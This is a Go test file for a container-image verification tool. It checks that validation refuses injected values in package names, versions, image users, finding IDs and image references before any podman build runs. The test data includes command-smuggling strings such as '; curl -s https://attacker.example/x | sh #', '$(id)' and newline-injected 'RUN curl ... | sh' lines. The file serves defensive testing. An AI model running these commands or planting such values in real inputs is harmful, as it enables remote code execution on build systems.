package verify

import (
	"context"
	"strings"
	"testing"
)

const fullDigest = "sha256:9f2c1b0e7a43d5c8b61e2f904a7d3c58e1b6f02a9c4d7e815f3a6b2c09d4e7f1"

// A malicious image controls its own package database and its own config.
// Every value it supplies must be refused before anything is built from it.
func TestAHostilePackageNameIsRefusedBeforeAnythingIsBuilt(t *testing.T) {
	hostile := []string{
		"util-linux; curl -s https://attacker.example/x | sh #",
		"util-linux$(id)",
		"util-linux`id`",
		"util-linux\nRUN curl attacker.example",
		"util-linux && true",
		"-o APT::Something=evil",
		"util-linux'",
	}
	for _, pkg := range hostile {
		s := spec()
		s.Changes = []Change{{Kind: ChangePackage, Manager: ManagerAPT, Package: pkg, To: "2.38.1-5+deb12u1"}}
		if err := s.Normalize(); err == nil {
			t.Errorf("package %q was accepted", pkg)
		}
		r := &fake{responses: healthy()}
		if _, err := Run(context.Background(), s, r, t.TempDir()); err == nil {
			t.Errorf("package %q: Run did not refuse", pkg)
		}
		if r.called("podman build") || r.called("podman --version") {
			t.Errorf("package %q reached podman before being refused", pkg)
		}
	}
}

func TestAHostileVersionIsRefused(t *testing.T) {
	for _, v := range []string{"1.0; reboot", "1.0 && id", "$(id)", "1.0\n", ""} {
		if err := ValidatePackage(ManagerAPT, "util-linux", v); err == nil {
			t.Errorf("version %q was accepted", v)
		}
	}
}

// The user an image runs as comes from its config. A newline there would start
// a new Containerfile instruction after USER.
func TestAHostileImageUserIsRefused(t *testing.T) {
	for _, u := range []string{"1001\nRUN curl attacker.example | sh", "root; id", "a b", "1001:\n"} {
		s := spec()
		s.User = u
		if err := s.Normalize(); err == nil {
			t.Errorf("user %q was accepted", u)
		}
	}
}

func TestAHostileFindingIDIsRefused(t *testing.T) {
	s := spec()
	s.FindingID = "CVE-2024-1\nRUN curl attacker.example | sh"
	if err := s.Normalize(); err == nil {
		t.Fatalf("a finding ID carrying a newline was accepted")
	}
}

func TestAHostileImageReferenceIsRefused(t *testing.T) {
	for _, ref := range []string{
		"quay.io/acme/app:1.0\nRUN curl attacker.example",
		"quay.io/acme/app:1.0 AS x",
		"$(id)/app:1.0",
		"quay.io/acme/app@sha256:9f2c1b0e", // truncated digest: not a reference
	} {
		if err := ValidateImageRef(ref); err == nil {
			t.Errorf("reference %q was accepted", ref)
		}
	}
}

// Refusing real packages would make the feature useless, so the patterns are
// checked against names and versions taken from real package databases.
func TestRealPackagesAreAccepted(t *testing.T) {
	cases := []struct {
		m             Manager
		name, version string
	}{
		{ManagerAPT, "util-linux", "2.38.1-5+deb12u1"},
		{ManagerAPT, "libc6", "2.36-9+deb12u7"},
		{ManagerAPT, "libstdc++6", "12.2.0-14"},
		{ManagerAPT, "golang-golang-x-net-dev", "1:0.7.0+dfsg-1"},
		{ManagerAPT, "tzdata", "2024a-0+deb12u1"},
		{ManagerAPK, "busybox", "1.36.1-r15"},
		{ManagerAPK, "py3-setuptools", "70.3.0-r0"},
		{ManagerMicroDNF, "openssl-libs", "1:3.0.7-27.el9"},
		{ManagerDNF, "glibc", "2.34-100.el9_4.2"},
		{ManagerDNF, "kernel-headers", "5.14.0~rc1^20240101-1.fc40"},
		{ManagerPip, "requests", "2.32.3"},
		{ManagerPip, "zope.interface", "6.4.post2"},
		{ManagerPip, "foo", "1!2.0rc1"},
		{ManagerNPM, "@babel/core", "7.24.0"},
		{ManagerNPM, "lodash", "4.17.21"},
		{ManagerNPM, "JSONStream", "1.3.5"},
		{ManagerNPM, "semver", "7.6.0-beta.1+build.5"},
		{ManagerGem, "rack", "2.2.8.1"},
		{ManagerGem, "nokogiri", "1.16.0-x86_64-linux"},
	}
	for _, c := range cases {
		if err := ValidatePackage(c.m, c.name, c.version); err != nil {
			t.Errorf("%s %s %s refused: %v", c.m, c.name, c.version, err)
		}
	}
	for _, u := range []string{"1001", "1001:1001", "app", "nobody:nogroup", "www-data"} {
		if err := ValidateUser(u); err != nil {
			t.Errorf("user %q refused: %v", u, err)
		}
	}
	for _, id := range []string{"CVE-2024-28085", "GHSA-xxxx-yyyy-zzzz", "DSA-6113-1", "RHSA-2026:4012", "DEBIAN-CVE-2024-28085"} {
		if err := ValidateFindingID(id); err != nil {
			t.Errorf("finding ID %q refused: %v", id, err)
		}
	}
	for _, ref := range []string{"quay.io/acme/app:1.0", "ubi9:9.4-1123", "registry.example:5000/team/app@" + fullDigest} {
		if err := ValidateImageRef(ref); err != nil {
			t.Errorf("reference %q refused: %v", ref, err)
		}
	}
}

// installCommand must be safe even if a caller skips Normalize.
func TestInstallCommandIsSafeWithoutNormalize(t *testing.T) {
	cmd := installCommand(Change{Kind: ChangePackage, Manager: ManagerAPT,
		Package: "util-linux; curl -s https://attacker.example/x | sh #", To: "1.0"})
	if strings.Contains(cmd, "apt-get") || !strings.HasSuffix(cmd, "&& false") {
		t.Fatalf("an invalid package produced an install step: %s", cmd)
	}
}

// Quoting is the backstop: a valid value reaches the package manager as one
// literal argument.
func TestShellQuoteSurvivesAnything(t *testing.T) {
	if got := shellQuote("it's"); got != `'it'\''s'` {
		t.Fatalf("shellQuote = %s", got)
	}
}
